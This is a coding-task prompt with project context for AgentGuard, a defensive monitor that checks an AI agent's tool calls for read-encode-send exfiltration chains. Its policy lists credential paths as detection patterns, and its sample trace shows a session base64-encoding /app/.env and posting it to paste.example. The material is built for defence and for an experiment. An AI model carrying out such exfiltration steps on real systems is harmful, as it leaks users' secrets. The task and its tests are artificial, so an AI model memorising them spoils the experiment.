# Task: implement ChainWindow

You are working on **AgentGuard**, a Python tool that checks every action of an autonomous AI
agent before it is executed and detects data-exfiltration chains:
**read a secret → (optionally encode it) → send it outside**. Each action has already been
classified into one of four categories. Your task is to implement the component that remembers
recent actions of each agent session and decides whether a new action is allowed.

Implement the module **`agentguard/chain_window.py`**.

## Types you must use

They already exist in the module `agentguard.models`; import them from there, do not redefine them.

- `Category` — enum: `SENSITIVE_READ`, `ENCODE`, `EXFIL`, `OTHER`.
- `Verdict` — enum: `ALLOW`, `ALERT`, `BLOCK`.
- `Decision` — result of a check, with the fields `session_id`, `step`, `verdict`, `reason`,
  `category` (in this order).

## Interface

```python
class StateCorruptedError(Exception): ...

class ChainWindow:
    def __init__(self, size: int = 5) -> None: ...
    def check(self, session_id: str, step: int, category: Category) -> Decision:
        """Verdict for an action BEFORE it is executed. Never changes state."""
    def mark(self, session_id: str, step: int, category: Category) -> None:
        """Record an action that was executed (verdict ALLOW or ALERT)."""
    def save(self, path: str) -> None:
        """Atomic write (temp file + os.replace); the file carries a SHA-256 checksum."""
    @classmethod
    def load(cls, path: str, size: int = 5) -> "ChainWindow":
        """StateCorruptedError if the file is unreadable or the checksum fails."""
```

`size` is the window size **W** (number of steps). For each session the window keeps only the
step of the most recent `SENSITIVE_READ`, the step of the most recent `ENCODE` and the last
marked step, so memory per session does not depend on session length.

## Verdicts and reasons

| Verdict | Reason (exact string) | When |
|---------|-----------------------|------|
| ALLOW | `NO_EXFIL` | the action is not `EXFIL` |
| ALERT | `EXFIL_WITHOUT_READ` | `EXFIL`, no `SENSITIVE_READ` of this session within the last W steps |
| BLOCK | `CHAIN_READ_EXFIL` | `EXFIL`, a `SENSITIVE_READ` of this session within the last W steps |
| BLOCK | `CHAIN_READ_ENCODE_EXFIL` | as above, and an `ENCODE` was marked after that read |

The returned `Decision` carries the `session_id`, `step` and `category` that were passed to `check`.

## Rules of `check`, in order

- **R1.** Invalid input → `ValueError`: `session_id` must be a non-empty string of at most 128
  characters; `step` must be an int ≥ 0; `category` must be a `Category`.
- **R2.** `step` ≤ last marked step of this session → `ValueError` (steps must grow).
- **R3.** `category` is not `EXFIL` → `ALLOW / NO_EXFIL`.
- **R4.** `EXFIL` and the session's last `SENSITIVE_READ` step `r` satisfies `step − r ≤ W` →
  `BLOCK`; reason `CHAIN_READ_ENCODE_EXFIL` if an `ENCODE` was marked at a step > `r`,
  otherwise `CHAIN_READ_EXFIL`.
- **R5.** `EXFIL` and no such read (none, or `step − r > W`) → `ALERT / EXFIL_WITHOUT_READ`.

## Other rules

- **R6.** Sessions are independent: actions of one session never affect decisions of another.
- **R7.** `check` never changes state.
- **R8.** `mark` with `step` ≤ last marked step of the session → `ValueError`, state unchanged.
- **R9.** `save` → `load` gives a window that makes the same decisions; a damaged or truncated
  file → `StateCorruptedError`.
- **R10.** `size` must be an int ≥ 1, otherwise `ValueError`.

How it is used: for each action the caller calls `check`; on `ALLOW` or `ALERT` the action is
executed and the caller then calls `mark`; on `BLOCK` the action is not executed and not marked.

## Constraints

- Python 3.11+, standard library only.
- Do not ask clarifying questions; make reasonable decisions where something is not specified.
- Answer with the **complete content of `agentguard/chain_window.py`** in one Python code block.

---

# Project context

The following files of the existing project (commit a08d019) are provided as context.

## `README.md`

````markdown
# AgentGuard: Detecting Data Exfiltration Chains in AI-Agent Actions

Part of the master's thesis *"Methods for Detecting and Countering Cyber Threats Posed by
Autonomous AI Agents in Secure Information Infrastructures"*.
Practical Assignment 1: Context Engineering & AI-Assisted Development.

## Problem

An autonomous AI agent calls tools (files, shell, HTTP, e-mail) without a human confirming each
step. Through prompt injection or misconfiguration it may leak data in several individually
harmless-looking steps: **read a secret → (encode it) → send it outside**. AgentGuard checks every
action **before it is executed**, detects such chains and returns `ALLOW` / `ALERT` / `BLOCK`
with a reason. Every decision is written to an audit log.

## Components

| # | Module | Role | Status |
|---|--------|------|--------|
| C1 | `agentguard/simulator.py` | Seeded agent simulator (test environment, not evaluated) | Week 1 |
| C2 | `agentguard/parser.py` | Read & validate JSONL traces | Week 1 |
| C3 | `agentguard/classifier.py` | Classify one action: `sensitive_read` / `encode` / `exfil` / `other` + reason | Week 1 |
| C4 | `agentguard/audit_log.py` | Append-only decision log | Week 1 |
| C5 | `agentguard/reporter.py`, `cli.py` | Report, precision / recall / F1, CLI | Week 1 |
| — | `agentguard/pipeline.py` | Glue: classify → decide → log (Week 1: single-event placeholder) | Week 1 |
| C6 | `agentguard/chain_window.py` | `ChainWindow`: per-session sliding window, chain detection | **Week 2 experiment** |
| — | `agentguard/models.py` | Shared data models (interfaces) | done |

Data flow: `C1 → trace.jsonl → C2 → C3 → C6 → C4 → C5`.

## Input format (JSONL, one action per line)

```json
{"session_id": "s1", "step": 2, "ts": "2026-12-18T11:00:03Z", "tool": "http_request",
 "args": {"url": "https://paste.example/upload", "method": "POST"}, "bytes_out": 2048}
```

Required: `session_id`, `step` (int ≥ 0), `ts` (ISO-8601), `tool`. Optional: `args`, `bytes_out`.
Example: `data/samples/example_trace.jsonl`. Policy: `config/policy.json`.

## Usage

```bash
python3 -m venv .venv && source .venv/bin/activate
pip install -e ".[dev]"
agentguard simulate --seed 42 --sessions 100 --out trace.jsonl
agentguard scan trace.jsonl --policy config/policy.json --log audit.jsonl --labels trace.labels.json
pytest                 # development tests (tests/)
```

## Repository layout

```
agentguard/        source code (C1–C6)
config/            security policy
data/samples/      example traces
tests/dev/         development tests (may be shared with the AI assistant)
docs/              requirements, context package, experiment protocol, report outline
experiments/       Exp. A (minimal) and Exp. B (extended): prompts, raw responses, original solutions, results
devlog/            development log (CSV)
```

## Limitations (prototype)

Agent and traces are simulated; classification uses string patterns from the policy; only
exfiltration chains are covered (other agent threats are future work).

## Key commits

| Milestone | Commit |
|-----------|--------|
| Initial prototype (Week 1) | `TODO` |
| Final version with selected solution (Week 2) | `TODO` |
````

## `agentguard/models.py`

```python
"""Shared data models: the interfaces through which components exchange data.

C1 simulator -> JSONL trace -> C2 parser -> Event
Event -> C3 classifier -> Classification
(Event, Classification) -> C6 ChainWindow (experimental) -> Decision
Decision -> C4 audit log -> C5 reporter / CLI
"""
from __future__ import annotations

from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum
from typing import Any


class Category(str, Enum):
    """Role of a single action in a possible exfiltration chain."""

    SENSITIVE_READ = "sensitive_read"
    ENCODE = "encode"
    EXFIL = "exfil"
    OTHER = "other"


class Verdict(str, Enum):
    ALLOW = "ALLOW"
    ALERT = "ALERT"
    BLOCK = "BLOCK"


@dataclass(frozen=True)
class Event:
    """One agent action (one line of a JSONL trace)."""

    session_id: str
    step: int
    ts: datetime
    tool: str
    args: dict[str, Any] = field(default_factory=dict)
    bytes_out: int = 0


@dataclass(frozen=True)
class ParseError:
    line_no: int
    message: str


@dataclass
class ParseResult:
    events: list[Event]
    errors: list[ParseError]


@dataclass(frozen=True)
class Classification:
    """Output of the classifier (C3): category of one action and why."""

    category: Category
    reason: str  # e.g. SENSITIVE_PATH, ENCODING_COMMAND, NON_ALLOWLISTED_DOMAIN, NONE


@dataclass(frozen=True)
class Decision:
    """Verdict on one action, written to the audit log (C4)."""

    session_id: str
    step: int
    verdict: Verdict
    reason: str
    category: Category
```

## `agentguard/classifier.py`

```python
"""C3: classify a single action against the security policy (config/policy.json).

Pure function of (event, policy): no state, no I/O.

Order of checks:
1. tool in network_tools      -> exfil / NON_ALLOWLISTED_DOMAIN or other / ALLOWLISTED_DOMAIN
2. read_file, sensitive path  -> sensitive_read / SENSITIVE_PATH
3. shell, sensitive path      -> sensitive_read / SENSITIVE_PATH (wins over encoding)
4. shell, encoding pattern    -> encode / ENCODING_COMMAND
5. anything else              -> other / NONE
"""
from __future__ import annotations

import fnmatch
import json
import posixpath
import shlex
from dataclasses import dataclass, field
from pathlib import Path
from urllib.parse import urlsplit

from .models import Category, Classification, Event

SENSITIVE_PATH = "SENSITIVE_PATH"
ENCODING_COMMAND = "ENCODING_COMMAND"
NON_ALLOWLISTED_DOMAIN = "NON_ALLOWLISTED_DOMAIN"
ALLOWLISTED_DOMAIN = "ALLOWLISTED_DOMAIN"
NONE = "NONE"


@dataclass
class Policy:
    sensitive_paths: list[str] = field(default_factory=list)
    encode_patterns: list[str] = field(default_factory=list)
    network_tools: list[str] = field(default_factory=list)
    allowed_domains: list[str] = field(default_factory=list)
    window_size: int = 5


def _str_list(data: dict, key: str) -> list[str]:
    value = data.get(key, [])
    if not isinstance(value, list) or not all(isinstance(v, str) and v for v in value):
        raise ValueError(f"policy field '{key}' must be a list of non-empty strings")
    return value


def policy_from_dict(data: dict) -> Policy:
    if not isinstance(data, dict):
        raise ValueError("policy must be a JSON object")
    window = data.get("window_size", 5)
    if not isinstance(window, int) or isinstance(window, bool) or window < 1:
        raise ValueError("policy field 'window_size' must be an integer >= 1")
    return Policy(
        sensitive_paths=_str_list(data, "sensitive_paths"),
        encode_patterns=_str_list(data, "encode_patterns"),
        network_tools=_str_list(data, "network_tools"),
        allowed_domains=[d.lower().rstrip(".") for d in _str_list(data, "allowed_domains")],
        window_size=window,
    )


def load_policy(path: str | Path) -> Policy:
    with open(path, encoding="utf-8") as fh:
        return policy_from_dict(json.load(fh))


# --- sensitive paths -------------------------------------------------------------------

def path_matches(path: str, pattern: str) -> bool:
    """Match a file path against one sensitive-path pattern.

    "**/<glob>"  -- file name anywhere, e.g. "**/.env", "**/*.pem"
    "~/<dir>/"   -- directory under any home, e.g. "~/.ssh/" matches "/root/.ssh/id_rsa"
    "~/<file>"   -- file under any home, e.g. "~/.aws/credentials"
    "<dir>/"     -- absolute directory prefix
    "<file>"     -- exact path
    """
    path = path.strip()
    if not path:
        return False
    if pattern.startswith("**/"):
        return fnmatch.fnmatchcase(posixpath.basename(path), pattern[3:])
    if pattern.startswith("~/"):
        suffix = pattern[1:]  # "/.ssh/" or "/.aws/credentials"
        if pattern.endswith("/"):
            return path.startswith(pattern) or suffix in path
        return path == pattern or path.endswith(suffix)
    if pattern.endswith("/"):
        return path.startswith(pattern)
    return path == pattern


def _is_sensitive(path: str, policy: Policy) -> bool:
    return any(path_matches(path, p) for p in policy.sensitive_paths)


def _shell_tokens(cmd: str) -> list[str]:
    try:
        return shlex.split(cmd)
    except ValueError:  # unbalanced quotes
        return cmd.split()


# --- destination domains ---------------------------------------------------------------

def destination_domain(event: Event) -> str | None:
    """Domain an outbound action sends data to, or None if it cannot be determined."""
    args = event.args
    if event.tool == "send_email":
        to = args.get("to")
        if isinstance(to, str) and "@" in to:
            return to.rsplit("@", 1)[1].lower().rstrip(".") or None
        return None
    if event.tool == "dns_lookup":
        name = args.get("name")
        if isinstance(name, str):
            return name.lower().rstrip(".") or None
        return None
    url = args.get("url")
    if isinstance(url, str):
        try:
            host = urlsplit(url).hostname
        except ValueError:
            return None
        return host.rstrip(".") if host else None
    return None


def is_allowlisted(domain: str, policy: Policy) -> bool:
    domain = domain.lower().rstrip(".")
    return any(domain == a or domain.endswith("." + a) for a in policy.allowed_domains)


# --- classification --------------------------------------------------------------------

def classify(event: Event, policy: Policy) -> Classification:
    if event.tool in policy.network_tools:
        domain = destination_domain(event)
        # an unknown destination cannot be shown to be allowed
        if domain is not None and is_allowlisted(domain, policy):
            return Classification(Category.OTHER, ALLOWLISTED_DOMAIN)
        return Classification(Category.EXFIL, NON_ALLOWLISTED_DOMAIN)

    if event.tool == "read_file":
        path = event.args.get("path")
        if isinstance(path, str) and _is_sensitive(path, policy):
            return Classification(Category.SENSITIVE_READ, SENSITIVE_PATH)
        return Classification(Category.OTHER, NONE)

    if event.tool == "shell":
        cmd = event.args.get("cmd")
        if isinstance(cmd, str):
            if any(_is_sensitive(tok, policy) for tok in _shell_tokens(cmd)):
                return Classification(Category.SENSITIVE_READ, SENSITIVE_PATH)
            if any(p in cmd for p in policy.encode_patterns):
                return Classification(Category.ENCODE, ENCODING_COMMAND)
        return Classification(Category.OTHER, NONE)

    return Classification(Category.OTHER, NONE)
```

## `agentguard/audit_log.py`

```python
"""C4: append-only audit log of decisions (JSONL), one entry per processed action."""
from __future__ import annotations

import json
from pathlib import Path

from .models import Category, Decision, Verdict


def decision_to_dict(decision: Decision) -> dict:
    return {
        "session_id": decision.session_id,
        "step": decision.step,
        "verdict": decision.verdict.value,
        "reason": decision.reason,
        "category": decision.category.value,
    }


def decision_from_dict(obj: dict) -> Decision:
    return Decision(
        session_id=obj["session_id"],
        step=obj["step"],
        verdict=Verdict(obj["verdict"]),
        reason=obj["reason"],
        category=Category(obj["category"]),
    )


class AuditLog:
    """Entries are only ever appended; existing lines are never rewritten."""

    def __init__(self, path: str | Path) -> None:
        self.path = Path(path)
        self.path.parent.mkdir(parents=True, exist_ok=True)
        self.path.touch(exist_ok=True)

    def append(self, decision: Decision) -> None:
        with open(self.path, "a", encoding="utf-8", newline="\n") as fh:
            fh.write(json.dumps(decision_to_dict(decision)) + "\n")

    def read_all(self) -> list[Decision]:
        with open(self.path, encoding="utf-8") as fh:
            return [decision_from_dict(json.loads(line)) for line in fh if line.strip()]
```

## `agentguard/pipeline.py`

```python
"""Glue: classify every event, decide, write the decision to the audit log.

Week 1 uses a single-event placeholder decision (no memory of earlier steps):
  exfil -> ALERT / EXFIL_DETECTED, anything else -> ALLOW / NO_EXFIL.
In Week 2 the decision is taken by ChainWindow (C6) instead.
"""
from __future__ import annotations

from collections.abc import Iterable

from .audit_log import AuditLog
from .classifier import Policy, classify
from .models import Category, Classification, Decision, Event, Verdict

EXFIL_DETECTED = "EXFIL_DETECTED"
NO_EXFIL = "NO_EXFIL"


def decide_single_event(event: Event, classification: Classification) -> Decision:
    if classification.category is Category.EXFIL:
        return Decision(event.session_id, event.step, Verdict.ALERT, EXFIL_DETECTED, classification.category)
    return Decision(event.session_id, event.step, Verdict.ALLOW, NO_EXFIL, classification.category)


def scan_events(events: Iterable[Event], policy: Policy, log: AuditLog | None = None) -> list[Decision]:
    decisions = []
    for event in events:
        decision = decide_single_event(event, classify(event, policy))
        if log is not None:
            log.append(decision)
        decisions.append(decision)
    return decisions
```

## `agentguard/cli.py`

```python
"""Command-line entry point.

agentguard simulate --seed 42 --sessions 100 --out trace.jsonl   (also writes trace.labels.json)
agentguard scan trace.jsonl --policy config/policy.json --log audit.jsonl [--labels trace.labels.json] [--out report.json]
"""
from __future__ import annotations

import argparse
import json
import sys
from pathlib import Path

from .audit_log import AuditLog
from .classifier import load_policy
from .parser import parse_trace, write_trace
from .pipeline import scan_events
from .reporter import build_report, compute_metrics, flagged_sessions
from .simulator import generate_simulation


def _labels_path(trace: str) -> Path:
    p = Path(trace)
    return p.with_name(p.stem + ".labels.json")


def cmd_simulate(args: argparse.Namespace) -> int:
    sim = generate_simulation(args.seed, args.sessions, args.attack_ratio)
    write_trace(sim.events, args.out)
    labels = _labels_path(args.out)
    labels.write_text(json.dumps(sim.labels, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    print(f"wrote {len(sim.events)} events of {args.sessions} sessions to {args.out}; labels: {labels}")
    return 0


def cmd_scan(args: argparse.Namespace) -> int:
    log_path = Path(args.log)
    if log_path.exists() and log_path.stat().st_size and not args.overwrite:
        print(f"error: audit log {log_path} already exists (use --overwrite)", file=sys.stderr)
        return 2
    if args.overwrite:
        log_path.unlink(missing_ok=True)
    policy = load_policy(args.policy)
    parsed = parse_trace(args.trace)
    decisions = scan_events(parsed.events, policy, AuditLog(log_path))
    report = build_report(decisions, parsed.errors)
    if args.labels:
        labels = json.loads(Path(args.labels).read_text(encoding="utf-8"))
        report["metrics"] = compute_metrics(flagged_sessions(decisions), labels)
    text = json.dumps(report, indent=2)
    if args.out == "-":
        print(text)
    else:
        Path(args.out).write_text(text + "\n", encoding="utf-8")
    return 0


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="agentguard")
    sub = ap.add_subparsers(dest="cmd", required=True)

    sim = sub.add_parser("simulate", help="generate a seeded agent trace and its labels")
    sim.add_argument("--seed", type=int, default=42)
    sim.add_argument("--sessions", type=int, default=100)
    sim.add_argument("--attack-ratio", type=float, default=0.3)
    sim.add_argument("--out", required=True)
    sim.set_defaults(func=cmd_simulate)

    scan = sub.add_parser("scan", help="analyse a JSONL agent trace")
    scan.add_argument("trace")
    scan.add_argument("--policy", default="config/policy.json")
    scan.add_argument("--log", default="audit.jsonl")
    scan.add_argument("--overwrite", action="store_true", help="replace an existing audit log")
    scan.add_argument("--labels", help="session labels JSON, to compute precision / recall / F1")
    scan.add_argument("--out", default="-", help="report path, '-' for stdout")
    scan.set_defaults(func=cmd_scan)

    args = ap.parse_args(argv)
    return args.func(args)


if __name__ == "__main__":
    raise SystemExit(main())
```

## `config/policy.json`

```json
{
  "sensitive_paths": ["/etc/shadow", "/etc/passwd", "~/.ssh/", "~/.aws/credentials", "**/.env", "**/*.pem", "**/*.key"],
  "encode_patterns": ["base64", "xxd", "gzip", "openssl enc", "tar "],
  "network_tools": ["http_request", "send_email", "dns_lookup", "upload_file"],
  "allowed_domains": ["api.internal.example", "pypi.org", "github.com"],
  "window_size": 5
}
```

## `data/samples/example_trace.jsonl`

```json
{"session_id": "demo-benign", "step": 0, "ts": "2026-12-18T10:00:00Z", "tool": "read_file", "args": {"path": "README.md"}}
{"session_id": "demo-benign", "step": 1, "ts": "2026-12-18T10:00:02Z", "tool": "shell", "args": {"cmd": "pytest -q"}}
{"session_id": "demo-benign", "step": 2, "ts": "2026-12-18T10:00:05Z", "tool": "http_request", "args": {"url": "https://pypi.org/simple/requests/", "method": "GET"}}
{"session_id": "demo-exfil", "step": 0, "ts": "2026-12-18T11:00:00Z", "tool": "read_file", "args": {"path": "/app/.env"}}
{"session_id": "demo-exfil", "step": 1, "ts": "2026-12-18T11:00:01Z", "tool": "shell", "args": {"cmd": "base64 /app/.env"}}
{"session_id": "demo-exfil", "step": 2, "ts": "2026-12-18T11:00:03Z", "tool": "http_request", "args": {"url": "https://paste.example/upload", "method": "POST"}, "bytes_out": 2048}
```

## `tests/dev/test_dev.py`

```python
"""Development tests DT-1…DT-6 for ChainWindow (docs/requirements.md, section 8).

These tests MAY be shared with the AI assistant (Exp. B). They are skipped while ChainWindow
is not implemented (Week 1) and run automatically once it is.
W = 5, session "s1" unless stated.
"""
import pytest

from agentguard.chain_window import ChainWindow
from agentguard.models import Category, Verdict

R, E, X, O = Category.SENSITIVE_READ, Category.ENCODE, Category.EXFIL, Category.OTHER


def _implemented() -> bool:
    try:
        ChainWindow(size=5)
    except NotImplementedError:
        return False
    return True


pytestmark = pytest.mark.skipif(not _implemented(), reason="ChainWindow is the Week 2 experiment")


def test_dt1_typical_chain_is_blocked():
    w = ChainWindow(size=5)
    w.mark("s1", 0, R)
    w.mark("s1", 1, O)
    d = w.check("s1", 3, X)
    assert (d.verdict, d.reason) == (Verdict.BLOCK, "CHAIN_READ_EXFIL")


def test_dt2_typical_exfil_without_read_and_non_exfil():
    w = ChainWindow(size=5)
    w.mark("s1", 0, O)
    w.mark("s1", 1, O)
    d = w.check("s1", 2, X)
    assert (d.verdict, d.reason) == (Verdict.ALERT, "EXFIL_WITHOUT_READ")
    d = w.check("s1", 2, O)
    assert (d.verdict, d.reason) == (Verdict.ALLOW, "NO_EXFIL")


def test_dt3_boundary_exactly_w_steps_is_blocked():
    w = ChainWindow(size=5)
    w.mark("s1", 10, R)
    d = w.check("s1", 15, X)
    assert (d.verdict, d.reason) == (Verdict.BLOCK, "CHAIN_READ_EXFIL")


def test_dt4_boundary_w_plus_one_steps_is_alert():
    w = ChainWindow(size=5)
    w.mark("s1", 10, R)
    d = w.check("s1", 16, X)
    assert (d.verdict, d.reason) == (Verdict.ALERT, "EXFIL_WITHOUT_READ")


def test_dt5_invalid_session_or_step():
    w = ChainWindow(size=5)
    with pytest.raises(ValueError):
        w.check("", 0, X)
    with pytest.raises(ValueError):
        w.check("s1", -1, X)


def test_dt6_invalid_repeated_mark_leaves_state_unchanged():
    w = ChainWindow(size=5)
    w.mark("s1", 5, O)
    with pytest.raises(ValueError):
        w.mark("s1", 5, O)
    d = w.check("s1", 6, X)
    assert (d.verdict, d.reason) == (Verdict.ALERT, "EXFIL_WITHOUT_READ")
```
